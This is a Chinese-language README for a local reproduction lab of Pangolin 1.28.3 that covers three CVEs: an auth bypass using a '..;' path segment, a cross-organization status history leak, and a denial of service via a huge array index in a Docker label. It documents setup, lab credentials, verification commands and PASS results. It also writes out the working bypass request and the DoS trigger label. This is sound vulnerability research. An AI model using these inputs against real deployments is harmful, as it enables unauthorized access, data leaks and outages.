# Pangolin 1.28.3 —— 复现镜像 + CVE-2026-162435 / 162460 / 162461 复现交付

本目录是交付根目录：一个 **Pangolin 1.28.3**（`github.com/fosrl/pangolin`，上游 tag `1.28.3`）
的单容器完整复现镜像（`role=repro`），以及 3 条 CVE 的 PoC、抓包证据与复现报告：

- **CVE-2026-162435**（种子；GHSA-8w2p-g68x-r9xv）：Bypass Auth 路径规则被 `..;` 路径段绕过
- **CVE-2026-162460**（扩展候选，discovered_from = CVE-2026-162435；GHSA-35r6-32wj-j7jm）：
  `getBatchedStatusHistory()` 缺少 orgId 过滤导致跨组织状态历史信息泄露
- **CVE-2026-162461**（扩展候选，discovered_from = CVE-2026-162435；GHSA-mccc-mm6f-2449）：
  Docker 标签无界数组下标阻塞事件循环导致拒绝服务

交付文件：

- 交付契约：`MANIFEST.json`（镜像 digest、外部 tar 校验和、CVE 条目、nonce、PCAP 绑定、瘦身审计）
- 报告：`REPORT-CVE-2026-162435.md`、`REPORT-CVE-2026-162460.md`、`REPORT-CVE-2026-162461.md`
- PoC：`poc/cve-2026-162435.py`、`poc/cve-2026-162460.py`、`poc/cve-2026-162461.py`
- 证据：`evidence/CVE-2026-162435.pcap`、`evidence/CVE-2026-162460.pcap`、`evidence/CVE-2026-162461.pcap`、
  `evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展候选文档：`docs/CVE-2026-162435-nvd-candidates.md`

## 镜像

- 交付镜像 tag：`pangolin:1.28.3`
- digest：`sha256:ac4b82a1c009c5b9868778dcb848db43b626a5032eab84dec11bedaac14fe990`
- 镜像大小：708,908,236 字节（`docker image inspect`）
- 交付 tar：**不在交付目录内**，由交付方放在外部 tar 目录（本机为 `/home/wsl/chat/docker_tar/`，
  校验和以 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes` 为准；用 `sha256sum *.tar`
  对照，文件名前缀形式可用 `ls *.tar` 自发现）。
- 构建材料（Dockerfile、Pangolin 1.28.3 源码树、config、badger 插件源码、Traefik 二进制、webapp）
  由 `clean-delivery.sh` 归档到兄弟目录 `pangolin_1.28.3_build/`。
- 镜像构成（多阶段，见 `MANIFEST.json` 的 `image.slimming`）：
  - 构建阶段：`node:24-bookworm-slim` + `python3 make g++` + `npm ci`，按上游 Dockerfile 相同步骤
    （`set:oss`、`set:sqlite`、`db:generate`、`next build`、`esbuild`、`npm prune --omit=dev`、
    `trace-deps.mjs`）重编 Pangolin 1.28.3；
  - 运行阶段：`node:24-bookworm-slim` + Pangolin standalone 产物 + Traefik v3.7.0（官方 release 二进制）
    + badger v1.7.0 local plugin 源码 + Tomcat 9（bin/lib/conf/temp）+ JRE 8（temurin jammy）。

## 导入镜像

```bash
# 在外部 tar 目录里执行（交付目录内不含任何 *.tar）
docker load -i *.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '(^|/)pangolin:1.28.3$' | head -1)
echo "$IMG"
sha256sum *.tar      # 与 MANIFEST.json 的 image.tar_sha256 / tar_bytes 对照
```

## 启动

```bash
docker run -d --name pangolin_cve_162435 -P pangolin:1.28.3
PORT=$(docker port pangolin_cve_162435 80/tcp | head -1 | awk -F: '{print $NF}')       # Traefik（种子 CVE）
APIPORT=$(docker port pangolin_cve_162435 3000/tcp | head -1 | awk -F: '{print $NF}') # 外部 API（扩展候选）
docker logs -f pangolin_cve_162435    # 等到出现 [entrypoint] READY（约 10-20 秒；首次启动自动 bootstrap）
```

- 容器内 `:80` = Traefik（HTTP entrypoint `web`）。**请求必须带 `Host: app.pangolin-repro.com`**，
  Traefik 按 `Host(...)` 路由；不带 Host 头访问 `/` 会得到 Traefik 的 404，这是正常现象。
- 容器内同时运行：
  - Tomcat 9 后端 `127.0.0.1:8080`（受保护页 `/admin/index.html`、公开页 `/public/index.html`）
  - Pangolin 外部 API `:3000`（`EXPOSE 80 3000`，`-P` 会一并映射到宿主，供候选 CVE 的 PoC 直连）、
    内部 API/badger `:3001`、Next.js `:3002`、AI gateway `:3005`（3001/3002/3005/8080 不映射到宿主）
- 首次启动时 `/opt/lab/entrypoint.sh` 会经 API 自动创建：
  - server admin、组织 `lab`、域名 `pangolin-repro.com`（config 托管）、local site、HTTP 资源
    `app.pangolin-repro.com`（`ssl=false`、`sso=true`、`applyRules=true`）、target `127.0.0.1:8080`、
    PATH 规则 `ACCEPT /public/*`（Bypass Auth）——供 CVE-2026-162435；
  - 组织 `victim` 与其中的 Newt site “Victim Prod Site”（siteId=2，创建时自动写入一条 offline
    状态历史）——供 CVE-2026-162460；
  - 账号 `attacker@lab.pangolin.test`（**仅属于组织 `lab`**，lab 的 admin 角色）——供 162460 / 162461；
  - 账号 `admin@lab.pangolin.test`（服务端管理员，同时可访问 lab 与 victim，用于交叉核对）。
  - 数据库为 sqlite（`/app/config/db/db.sqlite`，容器可写层内）。
- 默认凭据（仅实验用，可用环境变量覆盖）：
  - 管理员：`admin@lab.pangolin.test` / `PangolinLab#Admin2026`（`LAB_ADMIN_EMAIL`、`LAB_ADMIN_PASSWORD`）
  - 攻击者：`attacker@lab.pangolin.test` / `AttackerLab#2026`（`LAB_ATTACKER_EMAIL`、`LAB_ATTACKER_PASSWORD`）
  - 初始化 token：`PANGOLIN_SETUP_TOKEN`（镜像内默认值见 `/opt/lab/entrypoint.sh`）
- 已知现象：日志里 `acmeCertSync: cannot stat path "config/letsencrypt/acme.json"` 是本 Lab 未启用
  ACME 的提示（`ssl=false`，不使用证书），不影响功能；`fetchServerIp` 无外网时会在启动时阻塞最多
  约 15 秒然后继续。
- **安全提示**：镜像内口令、server secret、初始化 token 都是实验用弱值/假数据；镜像只用与本机复现，
  `-P` 会把 **80 与 3000** 端口发布到宿主机所有接口，**严禁暴露到公网或不可信网络**。

## 一键验证

```bash
# CVE-2026-162435（种子；走 Traefik 端口，请求带 Host: app.pangolin-repro.com）
PORT=$(docker port pangolin_cve_162435 80/tcp | head -1 | awk -F: '{print $NF}')
python3 poc/cve-2026-162435.py --target "http://127.0.0.1:$PORT"
# 末行应为：REPRO_VERDICT: PASS ...

# CVE-2026-162460（扩展候选；直连外部 API 端口 3000）
APIPORT=$(docker port pangolin_cve_162435 3000/tcp | head -1 | awk -F: '{print $NF}')
python3 poc/cve-2026-162460.py --target "http://127.0.0.1:$APIPORT"
# 末行应为：REPRO_VERDICT: PASS ...

# CVE-2026-162461（扩展候选；直连外部 API 端口 3000，触发时健康探测阻塞约 5 秒，需放宽超时）
python3 poc/cve-2026-162461.py --target "http://127.0.0.1:$APIPORT" --timeout 120
# 末行应为：REPRO_VERDICT: PASS ...
```

CVE-2026-162435 手工对照（`curl --path-as-is`，`Host: app.pangolin-repro.com`）：

| 请求 | 预期 |
|---|---|
| `GET /admin/index.html`（无会话） | 302 跳登录页（未认证被拒） |
| `GET /public/index.html` | 200 公开页 |
| `GET /public/../admin/index.html` | 302 跳登录页（普通 `..` 被 Traefik sanitizePath 归一化） |
| `GET /public/..;/admin/index.html` | **200 受保护 admin 页（ADMIN-SECRET），未认证绕过成功** |

带抓包校验（需要 dumpcap，建议先手工抓包再让校验器复跑，避免 dumpcap 尚未就绪导致 0 帧；抓包 start
后等日志出现 “Capturing on” 并稍等 2–4 秒再 stop）：

```bash
# 例：CVE-2026-162435（162460/162461 同理，--port 用 3000 的宿主映射端口；162461 加 --timeout 120）
bash "$KIT/scripts/capture-pcap.sh" start CVE-2026-162435 --port "$PORT"
# 用 STARTED 行的 nonce 跑 PoC：
REPRO_NONCE=<nonce> python3 poc/cve-2026-162435.py --target "http://127.0.0.1:$PORT"
bash "$KIT/scripts/capture-pcap.sh" stop CVE-2026-162435 --summary
bash "$KIT/scripts/capture-pcap.sh" archive CVE-2026-162435 evidence/CVE-2026-162435.pcap
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-162435.py --target "http://127.0.0.1:$PORT" \
    --cve CVE-2026-162435 --nonce <nonce> --update-manifest
```

## 这个环境不展示什么（边界）

- CVE-2026-162435：不在修复版 1.29.0 上做“修复后应被拒”的实测（仅依据修复提交 146322ff 的代码/单元
  测试）；未覆盖大小写变体、其它 `;` 位置、`%3B`/`%2F` 编码变体；不使用官方 compose 的 gerbil /
  WireGuard / Newt / TLS(ACME) 拓扑（后端为同容器 Tomcat，local site + loopback target）；不模拟
  企业版/SaaS 构建。
- CVE-2026-162460：仅端到端实测了 `site-status-histories` 打包接口（同族的 resource / health-check
  打包接口未实测）；未在 1.29.0 上实测修复后行为；victim 站点历史仅来自创建 Newt site 时服务端自动
  写入的 `offline` 行。
- CVE-2026-162461：未测试更大下标/并发/内存耗尽边界（触发用 100000，已验证 5.17 秒事件循环阻塞与
  恢复）；未验证经 Traefik 的 Newt WS 入口（直连外部 API 端口 3000，服务端处理代码相同）；未在
  1.29.0 上实测。

## 状态表

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162435 | PASS | 100 | evidence/CVE-2026-162435.pcap | poc/cve-2026-162435.py | REPORT-CVE-2026-162435.md | /admin/index.html unauthenticated => denied; /public/../admin/index.html => denied; /public/..;/admin/index.html => 200 with Tomcat protected admin page (ADMIN_SECRET) without any session cookie; nonce=RV-6056de4675a4ebcb33c03ca3 |
| CVE-2026-162460 | PASS | 174 | evidence/CVE-2026-162460.pcap | poc/cve-2026-162460.py | REPORT-CVE-2026-162460.md | authenticated user of org 'lab' (attacker@lab.pangolin.test) read org 'victim' site 2 status history via /api/v1/org/lab/site-status-histories (degraded, downtime=100s, windows=1); direct /site/2 and /org/victim endpoints returned 403; nonexistent id returns no_data; leaked JSON identical to victim owner view; nonce=RV-8c8e1e628378d9a1a8dc2c7c |
| CVE-2026-162461 | PASS | 226 | evidence/CVE-2026-162461.pcap | poc/cve-2026-162461.py | REPORT-CVE-2026-162461.md | authenticated lab admin created a Newt site, sent newt/socket/containers with label pangolin.public-resources.labdospoc.targets[100000].hostname; Pangolin 1.28.3 setNestedProperty filled an array to index 100000 synchronously and blocked the event loop for 5.17s (health /api/v1/ baseline 3.5ms -> 5168ms); control index [50] stayed sub-second; server recovered after the stall; nonce=RV-a89cba16162c9403335ecd5b |

总计 3 条：PASS=3 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
